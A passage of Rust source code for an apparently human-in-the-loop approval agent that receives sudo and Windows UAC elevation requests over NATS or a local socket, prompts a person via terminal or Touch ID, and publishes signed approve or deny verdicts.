/// hook waits on for this request id.
async fn publish_authentication(
    nats: &async_nats::Client,
    request: &AuthRequestV1,
    decision: AuthDecisionV1,
) -> Result<()> {
    nats.publish(
        format!("oshioki.verdict.{}", request.request_id),
        serde_json::to_vec(&decision)?.into(),
    )
    .await
    .context("publish authentication decision")?;
    nats.flush().await?;
    info!(
        request_id = %escape_for_terminal(&request.request_id),
        host = %escape_for_terminal(&request.trusted.host),
        pam_user = %escape_for_terminal(&request.trusted.pam_user),
        "sudo authentication published"
    );
    Ok(())
}

/// Decodes and admits one Windows UAC elevation delivery over NATS.
fn dispatch_nats_uac(
    subject: &str,
    payload: &[u8],
    identity: &Arc<Identity>,
    decider: &Arc<Decider>,
    nats: Option<async_nats::Client>,
    admission: &RequestAdmission,
) {
    let envelope: UacEnvelopeV1 = match serde_json::from_slice(payload) {
        Ok(envelope) => envelope,
        Err(error) => {
            warn!(
                error = %escape_for_terminal(&error.to_string()),
                "ignoring malformed Windows UAC request"
            );
            return;
        }
    };
    if !identity_may_uac(identity, &envelope.request_id) {
        return;
    }
    let Some((permit, slot)) = admission.reserve_network(&envelope.host) else {
        admission.defer_network(subject, payload, identity, decider, nats);
        return;
    };
    let opened = match identity.open_uac_request(&envelope) {
        Ok(Some(opened)) => opened,
        Ok(None) => return,
        Err(error) => {
            warn!(
                request_id = %escape_for_terminal(&envelope.request_id),
                error = %escape_for_terminal(&error.to_string()),
                "ignoring Windows UAC request"
            );
            return;
        }
    };
    let payload_hash = payload_hash(&opened.raw);
    let claim = permit.claim(&uac_dedupe_key(&envelope.request_id), payload_hash);
    if matches!(claim, Claim::Duplicate) {
        warn!(
            request_id = %escape_for_terminal(&envelope.request_id),
            "discarding duplicate Windows UAC request"
        );
        return;
    }
    let identity = Arc::clone(identity);
    let decider = Arc::clone(decider);
    let recorder = admission.recorder.clone();
    tokio::spawn(async move {
        let _slot = slot;
        let mut receipt = recorder.follow(
            ClaimedRequest::WindowsUac(&opened),
            payload_hash,
            Transport::Nats,
            matches!(claim, Claim::Owner(_)),
        );
        if let Some(nats) = &nats
            && let Err(error) = publish_alive(nats, &opened.request.request_id).await
        {
            warn!(
                request_id = %escape_for_terminal(&opened.request.request_id),
                error = %escape_for_terminal(&error.to_string()),
                "native liveness acknowledgement failed; Windows UAC prompt suppressed"
            );
            return;
        }
        let verdict = resolve_uac_claim(
            claim,
            &identity,
            &decider,
            &opened,
            payload_hash,
            &mut receipt,
        )
        .await;
        let result = match verdict {
            Ok(Some(decision)) => match nats {
                Some(nats) => {
                    let published = publish_uac(&nats, &opened.request, decision).await;
                    receipt.delivered(published.is_ok());
                    published
                }
                None => Ok(()),
            },
            Ok(None) => Ok(()),
            Err(error) => Err(error),
        };
        if let Err(error) = result {
            warn!(
                request_id = %escape_for_terminal(&opened.request.request_id),
                error = %escape_for_terminal(&error.to_string()),
                "Windows UAC decision failed"
            );
        }
    });
}

async fn resolve_uac_claim(
    claim: Claim,
    identity: &Arc<Identity>,
    decider: &Decider,
    opened: &OpenedUacRequest,
    payload_hash: [u8; 32],
    receipt: &mut PendingReceipt<'_>,
) -> Result<Option<UacDecisionV1>> {
    let mut claim = claim;
    let mut lease = loop {
        match claim {
            Claim::Duplicate => return Ok(None),
            Claim::Owner(lease) => break lease,
            Claim::Attach(mut waiter) => {
                claim = match waiter.wait(opened.request.expires_at).await {
                    Relay::Answer(outcome) => {
                        return Ok(match outcome.as_ref() {
                            RequestOutcome::WindowsUac(decision) => Some(decision.as_ref().clone()),
                            RequestOutcome::Command(_)
                            | RequestOutcome::Authentication(_)
                            | RequestOutcome::Unanswered => None,
                        });
                    }
                    Relay::Expired => return Ok(None),
                    Relay::Abandoned => {
                        waiter.reclaim(&uac_dedupe_key(&opened.request.request_id), payload_hash)
                    }
                };
            }
        }
    };
    receipt.owns_claim();
    if opened.request.expires_at <= now() {
        receipt.ended(ReceiptOutcome::Expired);
    }
    let local = match lease.readiness(opened.request.expires_at).await {
        ApprovalReady::Unreviewed => LocalOutcome::Unreviewed,
        ApprovalReady::Expired => LocalOutcome::Expired,
        ApprovalReady::Prompt => {
            decide_uac(identity, decider, opened, lease.approval.as_ref()).await?
        }
    };
    let outcome = (&local).into();
    let decision = local.into_signed();
    lease.answered(match &decision {
        Some(decision) => RequestOutcome::WindowsUac(Box::new(decision.clone())),
        None => RequestOutcome::Unanswered,
    });
    receipt.ended(outcome);
    Ok(decision)
}

/// Dedupe key for one Windows UAC request, namespaced away from command and
/// authentication lanes so IDs minted independently can never collide.
fn uac_dedupe_key(request_id: &str) -> String {
    format!("uac:{request_id}")
}

fn identity_may_uac(identity: &Identity, request_id: &str) -> bool {
    if identity.device_kind() == DeviceKindV1::SecureEnclave {
        return true;
    }
    warn!(
        request_id = %escape_for_terminal(request_id),
        "ignoring Windows UAC request: this device holds a software key, which cannot \
         answer a Windows UAC elevation"
    );
    false
}

async fn decide_uac(
    identity: &Arc<Identity>,
    decider: &Decider,
    opened: &OpenedUacRequest,
    #[cfg_attr(not(target_os = "macos"), allow(unused_variables))] approval: Option<
        &PendingApproval,
    >,
) -> Result<LocalOutcome<UacDecisionV1>> {
    let request = &opened.request;
    if request.expires_at <= now() {
        bail!("Windows UAC request already expired");
    }
    match decider {
        #[cfg(target_os = "macos")]
        Decider::TouchId(prompt) => mac::decide_uac(prompt, identity, opened, approval).await,
        Decider::Auto(_) => {
            warn!(
                request_id = %escape_for_terminal(&request.request_id),
                "ignoring Windows UAC request: --auto never answers a Windows UAC elevation"
            );
            Ok(LocalOutcome::Failed)
        }
        Decider::Prompt(prompter) => {
            let summary = format!(
                "{}  #{}\n",
                uac_summary(request),
                request_digest(&opened.raw)
            );
            match prompter
                .ask_uac(&request.request_id, &summary, request.expires_at)
                .await?
            {
                UacAnswer::Approve => Ok(LocalOutcome::Signed(
                    identity.approve_uac(opened, &uac_reason_for_raw(request, &opened.raw))?,
                )),
                UacAnswer::Deny => Ok(LocalOutcome::Signed(identity.build_uac_deny(opened)?)),
                UacAnswer::Skipped => Ok(LocalOutcome::Dismissed),
                UacAnswer::Expired => Ok(LocalOutcome::Expired),
            }
        }
    }
}

fn uac_summary(request: &UacRequestV1) -> String {
    let trusted = &request.trusted;
    let requester = trusted.requesting_user.as_deref().map_or_else(
        || format!("Session {}", trusted.session_id),
        escape_for_terminal,
    );
    let app = escape_for_terminal(&uac_application_label(&request.observed));
    let publisher = escape_for_terminal(&uac_publisher_label(&request.observed));
    let origin = uac_origin_label(&request.observed);
    let desktop = if trusted.secure_desktop {
        "Secure desktop"
    } else {
        "Standard desktop"
    };
    format!(
        "Approve Windows UAC on {}\n  requested by: {requester}\n  elevates as: {} (Administrator)\n  application: {app}\n  publisher: {publisher}\n  origin: {origin}\n  prompt: {desktop}\n",
        escape_for_terminal(&trusted.host),
        escape_for_terminal(&trusted.target_admin_account),
    )
}

fn uac_reason_target(observed: &ObservedUacTargetV1) -> String {
    let ObservedUacTargetV1::Available(target) = observed else {
        return "unknown target".to_owned();
    };
    match &target.request_kind {
        UacRequestKindV1::Exe {
            application_name, ..
        } => {
            let exe = windows_path_basename(application_name);
            if let Some(pkg) = &target.msi_package {
                format!("{exe} ({})", windows_path_basename(&pkg.path))
            } else {
                exe.to_owned()
            }
        }
        UacRequestKindV1::Msi {
            path,
            package_name,
            product_name,
            ..
        } => target
            .msi_package
            .as_ref()
            .map(|b| windows_path_basename(&b.path))
            .or_else(|| path.as_deref().map(windows_path_basename))
            .or(package_name.as_deref().filter(|s| !s.is_empty()))
            .or(product_name.as_deref().filter(|s| !s.is_empty()))
            .unwrap_or("unknown target")
            .to_owned(),
        UacRequestKindV1::Com {
            clsid,
            friendly_name,
            ..
        } => match friendly_name.as_deref().filter(|s| !s.is_empty()) {
            Some(name) => format!("{name} ({clsid})"),
            None => clsid.clone(),
        },
        UacRequestKindV1::ActiveX {
            local_install_source,
        } => local_install_source
            .as_deref()
            .map(windows_path_basename)
            .or_else(|| {
                target
                    .binary
                    .as_ref()
                    .map(|b| windows_path_basename(&b.path))
            })
            .unwrap_or("ActiveX control")
            .to_owned(),
        UacRequestKindV1::PackagedApp {
            application_name,
            package_family_name,
            ..
        } => application_name
            .as_deref()
            .filter(|s| !s.is_empty())
            .map(windows_path_basename)
            .or_else(|| {
                target
                    .binary
                    .as_ref()
                    .map(|b| windows_path_basename(&b.path))
            })
            .or(package_family_name.as_deref().filter(|s| !s.is_empty()))
            .unwrap_or("unknown target")
            .to_owned(),
    }
}

fn uac_reason_risk_tags(observed: &ObservedUacTargetV1) -> Vec<&'static str> {
    let ObservedUacTargetV1::Available(target) = observed else {
        return vec!["[TARGET UNAVAILABLE]"];
    };
    let mut tags = Vec::new();
    if is_uac_shell_or_interpreter(target) {
        tags.push("[SHELL]");
    }
    match uac_effective_signature(target) {
        UacSignatureStatusV1::Unsigned => tags.push("[UNSIGNED]"),
        UacSignatureStatusV1::Invalid { .. } => tags.push("[INVALID SIGNATURE]"),
        UacSignatureStatusV1::Unavailable => tags.push("[UNVERIFIED]"),
        UacSignatureStatusV1::Verified { .. } => {
            if target.msi_package.is_some()
                && let Some(binary) = &target.binary
            {
                match &binary.signature {
                    UacSignatureStatusV1::Unsigned => tags.push("[UNSIGNED]"),
                    UacSignatureStatusV1::Invalid { .. } => tags.push("[INVALID SIGNATURE]"),
                    UacSignatureStatusV1::Verified { .. } | UacSignatureStatusV1::Unavailable => {}
                }
            }
        }
    }
    let is_internet = target
        .binary
        .as_ref()
        .and_then(|b| b.zone_id)
        .is_some_and(|z| z >= 3)
        || target
            .msi_package
            .as_ref()
            .and_then(|b| b.zone_id)
            .is_some_and(|z| z >= 3);
    if is_internet {
        tags.push("[INTERNET]");
    }
    if target.trust_state != UacTrustStateV1::Trusted {
        tags.push("[UNTRUSTED]");
    }
    tags
}

fn uac_reason_for_raw(request: &UacRequestV1, raw: &[u8]) -> String {
    let trusted = &request.trusted;
    let short = |value: &str, limit| truncate_chars(&escape_for_terminal(value), limit);
    let head = format!(
        "approve UAC on {} as {}",
        short(&trusted.host, 16),
        short(&trusted.target_admin_account, 18),
    );
    let tags = uac_reason_risk_tags(&request.observed);
    let target_limit = if tags.is_empty() { 38 } else { 24 };
    let target = short(&uac_reason_target(&request.observed), target_limit);
    let publisher = short(&uac_publisher_label(&request.observed), 20);
    let body = if tags.is_empty() {
        format!("{target} ({publisher})")
    } else {
        format!("{} {target} ({publisher})", tags.join(" "))
    };
    sheet_reason(&head, &body, None, true, raw)
}

fn is_uac_subscription_acl_error(message: &str) -> bool {
    message.contains("oshioki.uac.")
        && (message.contains("Permissions Violation")
            || message.contains("Authorization Violation"))
}

async fn publish_uac(
    nats: &async_nats::Client,
    request: &UacRequestV1,
    decision: UacDecisionV1,
) -> Result<()> {
    nats.publish(
        format!("oshioki.verdict.{}", request.request_id),
        serde_json::to_vec(&decision)?.into(),
    )
    .await
    .context("publish Windows UAC decision")?;
    nats.flush().await?;
    let verb = match decision {
        UacDecisionV1::ApproveNative(_) => "approved",
        UacDecisionV1::ApproveWebauthn(_) => {
            unreachable!("agent never builds WebAuthn UAC approvals")
        }
        UacDecisionV1::Deny(_) => "denied",
    };
    info!(
        request_id = %escape_for_terminal(&request.request_id),
        host = %escape_for_terminal(&request.trusted.host),
        verb,
        "Windows UAC decision published"
    );
    Ok(())
}

/// Connect NATS and subscribe to requests, or return `None` when the network
/// is unset so the agent answers socket requests only. An unreachable NATS
/// is not an error: the client keeps connecting in the background and the
/// subscription takes effect the moment it lands.
async fn subscribe_requests(identity: &Identity) -> Result<Option<(async_nats::Client, Lane)>> {
    // Unset and unreachable are different states: the first is a
    // socket-only install answering exactly what it was told to, the second
    // is a network that has not come up yet.
    let Some(url) = env_nonempty("NATS_URL") else {
        info!("NATS_URL is not set; answering socket requests only (socket-only)");
        return Ok(None);
    };
    let nats = nats_connect_options()?
        .retry_on_initial_connect()
        .max_reconnects(None)
        .reconnect_delay_callback(reconnect_delay)
        .event_callback(|event| async move {
            match event {
                async_nats::Event::Connected => info!("NATS connected; watching for requests"),
                async_nats::Event::Disconnected => {
                    warn!("NATS disconnected; reconnecting in the background");
                }
                async_nats::Event::ServerError(error) => {
                    let rendered = escape_for_terminal(&error.to_string());
                    // NATS delivers SUB ACL rejections asynchronously as server
                    // errors without tearing down unrelated subscriptions. Do
                    // not emit the raw broker error string (which contains
                    // "Permissions Violation") so scripts/oshioki-laptop-setup's
                    // agent.log grep does not falsely abort when connecting to
                    // an older external broker whose ACL does not yet include
                    // `oshioki.uac.>`.
                    if is_uac_subscription_acl_error(&rendered) {
                        warn!(
                            "broker ACL does not yet include oshioki.uac.>; Windows UAC requests will not arrive until the agent subscribe ACL is widened (sudo requests and authentications remain active)"
                        );
                    } else {
                        warn!(error = %rendered, "NATS server error");
                    }
                }
                async_nats::Event::ClientError(error) => {
                    warn!(error = %escape_for_terminal(&error.to_string()), "NATS connect failed; retrying");
                }
                other => info!(event = %other, "NATS event"),
            }
        })
        .connect(&url)
        .await
        .context("connect to NATS")?;
    let requests = nats
        .subscribe("oshioki.request.>")
        .await
        .context("subscribe requests")?;
    // Contextual sudo authentication rides its own subject tree, so a
    // command approval and an authentication can never be confused for one
    // another by routing alone. Both streams feed the one dispatcher below,
    // which decides the lane from the envelope itself.
    //
    // A software identity does not subscribe at all: it can never produce an
    // assurance this lane accepts, so carrying every host's authentication
    // traffic to it only to refuse each one is waste. The socket path keeps
    // its refusal regardless — the hook connects to this agent by name
    // there, and silence would look like a transport fault rather than the
    // answer it is.
    let (authentications, uac) = if identity.device_kind() == DeviceKindV1::SecureEnclave {
        (
            Some(
                nats.subscribe("oshioki.auth.>")
                    .await
                    .context("subscribe authentications")?,
            ),
            Some(
                nats.subscribe("oshioki.uac.>")
                    .await
                    .context(
                        "subscribe Windows UAC requests on oshioki.uac.> (verify the agent NATS user's subscribe ACL includes oshioki.uac.>)",
                    )?,
            ),
        )
    } else {
        info!(
            "this device holds a software key; not subscribing to sudo authentications or Windows UAC requests"
        );
        (None, None)
    };
    info!(
        fingerprint = %identity.fingerprint(),
        "NATS connection in progress; requests are answered once it is up"
    );
    Ok(Some((nats, lane(requests, authentications, uac))))
}

/// Answer one opened request. Anything but a signed outcome means no verdict
/// was produced — the request expired, nobody answered the prompt, or the
/// Touch ID sheet was dismissed — and the caller must not publish anything.
/// Delivery (NATS or socket) is the caller's job, so every transport shares
/// this decider.
#[cfg(test)]
async fn decide(
    identity: &Arc<Identity>,
    decider: &Decider,
    opened: &OpenedRequest,
    approval: Option<&PendingApproval>,
) -> Result<LocalOutcome<DecisionV1>> {
    decide_with_context(
        identity,
        decider,
        opened,
        approval,
        CommandPromptContext::default(),
    )
    .await
}

async fn decide_with_context(
    identity: &Arc<Identity>,
    decider: &Decider,
    opened: &OpenedRequest,
    #[cfg_attr(not(target_os = "macos"), allow(unused_variables))] approval: Option<
        &PendingApproval,
    >,
    context: CommandPromptContext,
) -> Result<LocalOutcome<DecisionV1>> {
    let request = &opened.request;
    if request.expires_at <= now() {
        bail!("request already expired");
    }
    let approve = match decider {
        #[cfg(target_os = "macos")]
        Decider::TouchId(prompt) => {
            // The signature is the approval here, so this path builds the
            // whole decision rather than answering yes or no.
            return mac::decide_with_context(prompt, identity, opened, approval, context).await;
        }
        Decider::Auto(answer) => *answer,
        Decider::Prompt(prompter) => {
            use std::fmt::Write as _;
            let mut extra = String::new();
            if let Some(reason) = request.reason.as_deref().filter(|s| !s.is_empty()) {
                let _ = writeln!(
                    extra,
                    "  agent says (unverified): {}",
                    escape_for_terminal(reason)
                );
            }
            if let PromptFilterState::Evaluated(eval) = &context.filter {
                let _ = writeln!(
                    extra,
                    "  safety filter ({}): {} — {}",
                    escape_for_terminal(&eval.filter_name),
                    eval.verdict.label(),
                    escape_for_terminal(&eval.summary)
                );
            }
            let summary = format!(
                "{}{extra}  #{}\n",
                terminal_approval_summary(request),
                request_digest(&opened.raw)
            );
            // No answer means no signed verdict: the hook fails closed when
            // the deadline passes, and a Deny nobody typed would be a lie
            // about a request nobody read.
            let Some(answer) = prompter
                .ask(&request.request_id, &summary, request.expires_at)
                .await?
            else {
                info!(
                    request_id = %escape_for_terminal(&request.request_id),
                    host = %escape_for_terminal(&request.host),
                    "request expired unanswered"
                );
                return Ok(LocalOutcome::Expired);
            };
            answer
        }
    };
    let reason = approval_reason_for_raw(request, &opened.raw);
    let decision = if approve {
        identity.approve(opened, &reason)?
    } else {
        // An explicit refusal signs like an approval: the hook verifies the
        // denial against the pinned device, so no NATS credential suffices
        // to deny for it. Silence (timeout, dismissal) signs nothing.
        identity.deny(opened, &reason)?
    };
    Ok(LocalOutcome::Signed(decision))
}

/// Native Touch ID approvals for a Mac holding an enclave key.
#[cfg(target_os = "macos")]
fn native_decider(identity: &Arc<Identity>) -> Option<Decider> {
    if identity.signer_kind() != SignerKind::Enclave {
        return None;
    }
    if oshioki_enclave::app_running() {
        info!("approvals use the Oshioki window with Touch ID and a system sheet fallback");
    } else {
        info!("approvals use the system Touch ID sheet");
    }
    Some(Decider::TouchId(
        oshioki_agent::touchid::TouchIdPrompt::new(
            Box::new(mac::Screen),
            Arc::new(mac::Canceller(Arc::clone(identity))),
        ),
    ))
}

/// Only a Mac has a native prompt, and only for an enclave key.
#[cfg(not(target_os = "macos"))]
fn native_decider(_identity: &Arc<Identity>) -> Option<Decider> {
    None
}

/// Publishes one decision and says so in the log.
async fn publish(
    nats: &async_nats::Client,
    request: &oshioki_protocol::RequestV1,
    decision: DecisionV1,
) -> Result<()> {
    nats.publish(
        format!("oshioki.verdict.{}", request.request_id),
        serde_json::to_vec(&decision)?.into(),
    )
    .await
    .context("publish decision")?;
    nats.flush().await?;
    let verb = match decision {
        DecisionV1::ApproveNative(_) => "approved",
        DecisionV1::Approve(_) => unreachable!("agent never builds WebAuthn approvals"),
        DecisionV1::Deny(_) => "denied",
        DecisionV1::FilterDeny(_) => "filter-denied",
    };
    info!(
        request_id = %escape_for_terminal(&request.request_id),
        host = %escape_for_terminal(&request.host),
        verb,
        "decision published"
    );
    Ok(())
}

/// Publishes a liveness acknowledgement before the decider is invoked. It
/// carries no signature and cannot authorize a request; the hook uses it only
/// to distinguish a live native agent from an unavailable transport.
async fn publish_alive(nats: &async_nats::Client, request_id: &str) -> Result<()> {
    nats.publish(
        format!("oshioki.ack.{request_id}"),
        serde_json::to_vec(&AliveV1::for_request(request_id))?.into(),
    )
    .await
    .context("publish daemon acknowledgement")?;
    nats.flush().await.context("flush daemon acknowledgement")?;
    Ok(())
}

// ---------------------------------------------------------------------------
// Local socket — the hook's network-free fast path
// ---------------------------------------------------------------------------

/// File name of the agent socket inside the agent state directory, unless
/// `OSHIOKI_AGENT_SOCKET` overrides it.
const AGENT_SOCKET_NAME: &str = "agent.sock";

/// Resolve the socket path: explicit override first, then the state dir next
/// to the identity. The override is a parameter (rather than read here) so
/// tests do not mutate the process environment.
fn socket_path(
    identity_path: &std::path::Path,
    override_path: Option<std::ffi::OsString>,
) -> Result<PathBuf> {
    if let Some(path) = override_path {
        if path.is_empty() {
            bail!("OSHIOKI_AGENT_SOCKET is set but empty");
        }
        return Ok(PathBuf::from(path));
    }
    identity_path
        .parent()
        .context("identity path has no parent directory")
        .map(|parent| parent.join(AGENT_SOCKET_NAME))
}

/// Bind the agent socket, clearing a stale file left by a dead agent. A
/// live agent on the path is a second instance, which must not silently
/// double-prompt behind the first one, so that case is an error. Anything
/// that is not a socket file is never deleted.
fn bind_socket(path: &std::path::Path) -> Result<tokio::net::UnixListener> {
    if let Ok(listener) = tokio::net::UnixListener::bind(path) {
        restrict_socket(path)?;
        return Ok(listener);
    }
    if !std::fs::symlink_metadata(path)
        .with_context(|| format!("stat {}", path.display()))?
        .file_type()
        .is_socket()
    {
        bail!("socket path {} exists and is not a socket", path.display());
    }
    // The path is a socket file. If someone answers there, they own it.
    if std::os::unix::net::UnixStream::connect(path).is_ok() {
        bail!("another agent is already listening on {}", path.display());
    }
    std::fs::remove_file(path)
        .with_context(|| format!("remove stale socket {}", path.display()))?;
    let listener =
        tokio::net::UnixListener::bind(path).with_context(|| format!("bind {}", path.display()))?;
    restrict_socket(path)?;
    Ok(listener)
}

/// Owner-only permissions on the socket file. The state directory already
/// gates access, but a socket that outlives a permissive umask should not
/// stay world-accessible.
fn restrict_socket(path: &std::path::Path) -> Result<()> {
    let mut permissions = std::fs::metadata(path)
        .with_context(|| format!("stat {}", path.display()))?
        .permissions();
    permissions.set_mode(0o600);
    std::fs::set_permissions(path, permissions)
        .with_context(|| format!("chmod {}", path.display()))?;
    Ok(())
}

/// Accept hook connections forever. One failing accept must not kill the
/// listener, so errors are logged with a breather instead of propagated.
async fn serve_socket(
    listener: tokio::net::UnixListener,
    identity: Arc<Identity>,
    decider: Arc<Decider>,
    admission: Arc<RequestAdmission>,
) {
    loop {
        let (stream, _) = match listener.accept().await {
            Ok(accepted) => accepted,
            Err(error) => {
                warn!(
                    error = %escape_for_terminal(&error.to_string()),
                    "agent socket accept failed"
                );
                tokio::time::sleep(Duration::from_secs(1)).await;
                continue;
            }
        };
        let Some(permit) = admission.reserve() else {
            warn!("discarding socket request while agent work is at capacity");
            continue;
        };
        let identity = Arc::clone(&identity);
        let decider = Arc::clone(&decider);
        tokio::spawn(async move {
            if let Err(error) = handle_socket(stream, &identity, &decider, permit).await {
                warn!(
                    error = %escape_for_terminal(&error.to_string()),
                    "socket request failed"
                );
            }
        });
    }
}

/// Answer one hook connection: one framed envelope in, one framed verdict
/// out. Hanging up without a verdict means this agent is not answering, and
/// the hook falls back to NATS, where another agent may.
async fn handle_socket(
    stream: tokio::net::UnixStream,
    identity: &Arc<Identity>,
    decider: &Decider,
    permit: RequestPermit,
) -> Result<()> {
    let (mut reader, mut writer) = stream.into_split();
    let Some(bytes) = tokio::time::timeout(SOCKET_FRAME_TIMEOUT, read_frame(&mut reader))
        .await
        .context("socket frame timed out")??
    else {
        return Ok(());
    };
    // Same routing rule as the NATS lane: the envelope's own `type` decides,
    // not the transport it arrived on. The command envelope carries no type
    // tag, so nothing about the legacy path changes.
    match serde_json::from_slice::<EnvelopeTypeV1>(&bytes)
        .context("decode socket envelope")?
        .message_type
    {
        None => {}
        Some(message_type) if message_type == AUTH_ENVELOPE_TYPE => {
            return handle_socket_authentication(&bytes, identity, decider, permit, writer).await;
        }
        Some(message_type) => {
            warn!(
                envelope_type = %escape_for_terminal(&message_type),
                "ignoring socket envelope of an unknown type"
            );
            return Ok(());
        }
    }
    let envelope: RequestEnvelopeV1 =
        serde_json::from_slice(&bytes).context("decode socket envelope")?;
    let opened = match identity.open_request(&envelope) {
        Ok(Some(opened)) => opened,
        Ok(None) => return Ok(()),
        Err(error) => {
            warn!(
                request_id = %escape_for_terminal(&envelope.request_id),
                error = %escape_for_terminal(&error.to_string()),
                "ignoring socket request"
            );
            return Ok(());
        }
    };
    let payload_hash = payload_hash(&opened.raw);
    let recorder = permit.recorder.clone();
    let state_dir = permit.state_dir.clone();
    let settings_generation = Arc::clone(&permit.settings_generation);
    let claim = permit.claim(&envelope.request_id, payload_hash);
    if matches!(claim, Claim::Duplicate) {
        warn!(
            request_id = %escape_for_terminal(&envelope.request_id),
            "discarding duplicate socket request"
        );
        return Ok(());
    }
    let mut receipt = recorder.follow(
        ClaimedRequest::Command(&opened),
        payload_hash,
        Transport::Socket,
        matches!(claim, Claim::Owner(_)),
    );
    let alive = oshioki_protocol::socket_v1::encode_frame(&serde_json::to_vec(
        &AliveV1::for_request(&opened.request.request_id),
    )?)?;
    writer
        .write_all(&alive)
        .await
        .context("write socket acknowledgement")?;
    writer
        .flush()
        .await
        .context("flush socket acknowledgement")?;
    let Some(decision) = resolve_command_claim(
        claim,
        identity,
        decider,
        &opened,
        payload_hash,
        state_dir.as_deref(),
        &settings_generation,
        true,
        &mut receipt,
    )
    .await?
    else {
        return Ok(());
    };
    let frame = oshioki_protocol::socket_v1::encode_frame(&serde_json::to_vec(&decision)?)?;
    let written = writer.write_all(&frame).await;
    receipt.delivered(written.is_ok());
    written.context("write socket verdict")?;
    info!(
        request_id = %escape_for_terminal(&opened.request.request_id),
        "socket decision answered"
    );
    Ok(())
}

/// Answers one contextual sudo authentication over the local socket: the
/// same acknowledge-then-answer shape as the command lane, with no denial
/// frame. Hanging up without an assertion means this agent is not answering,
/// and the hook falls back to NATS and then to the password path.
async fn handle_socket_authentication(
    bytes: &[u8],
    identity: &Arc<Identity>,
    decider: &Decider,
    permit: RequestPermit,
    mut writer: tokio::net::unix::OwnedWriteHalf,
) -> Result<()> {
    let envelope: AuthEnvelopeV1 =
        serde_json::from_slice(bytes).context("decode socket authentication envelope")?;
    if !identity_may_authenticate(identity, &envelope.request_id) {
        return Ok(());
    }
    let opened = match identity.open_auth_request(&envelope) {
        Ok(Some(opened)) => opened,
        Ok(None) => return Ok(()),
        Err(error) => {
            warn!(
                request_id = %escape_for_terminal(&envelope.request_id),
                error = %escape_for_terminal(&error.to_string()),
                "ignoring socket authentication request"
            );
            return Ok(());
        }
    };
    let payload_hash = payload_hash(&opened.raw);
    let recorder = permit.recorder.clone();
    let state_dir = permit.state_dir.clone();
    let settings_generation = Arc::clone(&permit.settings_generation);
    let claim = permit.claim(&auth_dedupe_key(&envelope.request_id), payload_hash);
    if matches!(claim, Claim::Duplicate) {
        warn!(
            request_id = %escape_for_terminal(&envelope.request_id),
            "discarding duplicate socket authentication request"
        );
        return Ok(());
    }
    let mut receipt = recorder.follow(
        ClaimedRequest::Authentication(&opened),
        payload_hash,
        Transport::Socket,
        matches!(claim, Claim::Owner(_)),
    );
    let alive = oshioki_protocol::socket_v1::encode_frame(&serde_json::to_vec(
        &AliveV1::for_request(&opened.request.request_id),
    )?)?;
    writer
        .write_all(&alive)
        .await
        .context("write socket acknowledgement")?;
    writer
        .flush()
        .await
        .context("flush socket acknowledgement")?;
    let Some(decision) = resolve_authentication_claim_with_state(
        claim,
        identity,
        decider,
        &opened,
        payload_hash,
        state_dir.as_deref(),
        &settings_generation,
        true,
        &mut receipt,
    )
    .await?
    else {
        return Ok(());
    };
    let frame = oshioki_protocol::socket_v1::encode_frame(&serde_json::to_vec(&decision)?)?;
    let written = writer.write_all(&frame).await;
    receipt.delivered(written.is_ok());
    written.context("write socket authentication")?;
    info!(
        request_id = %escape_for_terminal(&opened.request.request_id),
        "socket authentication answered"
    );
    Ok(())
}

/// Read one length-delimited frame. A peer that hangs up before delivering
/// one has not answered.
async fn read_frame(reader: &mut tokio::net::unix::OwnedReadHalf) -> Result<Option<Vec<u8>>> {
    let mut prefix = [0u8; oshioki_protocol::socket_v1::FRAME_LEN_BYTES];
    match reader.read_exact(&mut prefix).await {
        Ok(_) => {}
        Err(error) if error.kind() == io::ErrorKind::UnexpectedEof => return Ok(None),
        Err(error) => return Err(error.into()),
    }
    let len = oshioki_protocol::socket_v1::decode_frame_len(prefix)?;
    let mut payload = vec![0u8; len];
    match reader.read_exact(&mut payload).await {
        Ok(_) => {}
        Err(error) if error.kind() == io::ErrorKind::UnexpectedEof => return Ok(None),
        Err(error) => return Err(error.into()),
    }
    Ok(Some(payload))
}

/// Where a verdict comes from: native Touch ID on a Mac holding an enclave
/// key, the terminal otherwise, or a fixed answer when the `unattended`
/// feature's `--auto` flag was given.
enum Decider {
    Auto(bool),
    Prompt(Prompter),
    #[cfg(target_os = "macos")]
    TouchId(oshioki_agent::touchid::TouchIdPrompt),
}

/// The system sheet is a summary. Leave room for the comparison code
/// even when a long command, environment or session cannot be shown.
fn sheet_reason(
    head: &str,
    body: &str,
    session: Option<&str>,
    omitted: bool,
    raw: &[u8],
) -> String {
    let suffix = format!(" #{}", request_digest(raw));
    let room = MAX_APPROVAL_REASON_CHARS - suffix.encode_utf16().count();
    let summary = format!("{head} {body}");
    let mark = if omitted { " …" } else { "" };
    if let Some(name) = session {
        let with_session = format!("{name}: {summary}{mark}");
        if with_session.encode_utf16().count() <= room {
            return format!("{with_session}{suffix}");
        }
    } else if summary.encode_utf16().count() + mark.encode_utf16().count() <= room {
        return format!("{summary}{mark}{suffix}");
    }
    let shown = truncate_chars(&summary, room - 2);
    format!("{} …{suffix}", shown.strip_suffix('…').unwrap_or(&shown))
}

fn sheet_folder(path: &str, limit: usize) -> String {
    let escaped = escape_for_terminal(path).replace('"', "\\\"");
    format!("\"{}\"", truncate_chars(&escaped, limit))
}

fn command_head(request: &oshioki_protocol::RequestV1, compact: bool) -> String {
    use std::fmt::Write as _;
    let (user, host, folder) = if compact { (8, 10, 12) } else { (26, 22, 32) };
    let verb = if request
        .execution
        .as_ref()
        .and_then(|context| context.edit.as_ref())
        .is_some()
    {
        "sudoedit"
    } else {
        "sudo"
    };
    let mut head = format!(
        "{}@{} {verb}",
        truncate_chars(&escape_for_terminal(&request.user), user),
        truncate_chars(&escape_for_terminal(&request.host), host)
    );
    if request.runas_uid != 0 {
        let _ = write!(head, " as uid {}", request.runas_uid);
    }
    if let Some(context) = &request.execution {
        let summary = context.summary();
        if !summary.is_empty() {
            let _ = write!(
                head,
                " {}",
                if compact {
                    truncate_chars(&summary, 42)
                } else {
                    summary
                }
            );
        }
    }
    let _ = write!(head, " in {}", sheet_folder(&request.cwd, folder));
    if let Some(context) = &request.execution {
        if let Some(caller) = context.caller_cwd.as_deref().filter(|_| !compact) {
            let join = if context.cwd_optional { "or" } else { "from" };
            let _ = write!(head, " {join} {}", sheet_folder(caller, 20));
        } else if context.cwd_optional {
            head.push_str(" or caller");
        }
    }
    head
}

fn approval_reason_for_raw(request: &oshioki_protocol::RequestV1, raw: &[u8]) -> String {
    // Keep at least 28 UTF-16 units for the executable after the comparison
    // code and separators, even with long account names and both folders.
    let mut head = command_head(request, false);
    let compact = head.encode_utf16().count() > 114;
    if compact {
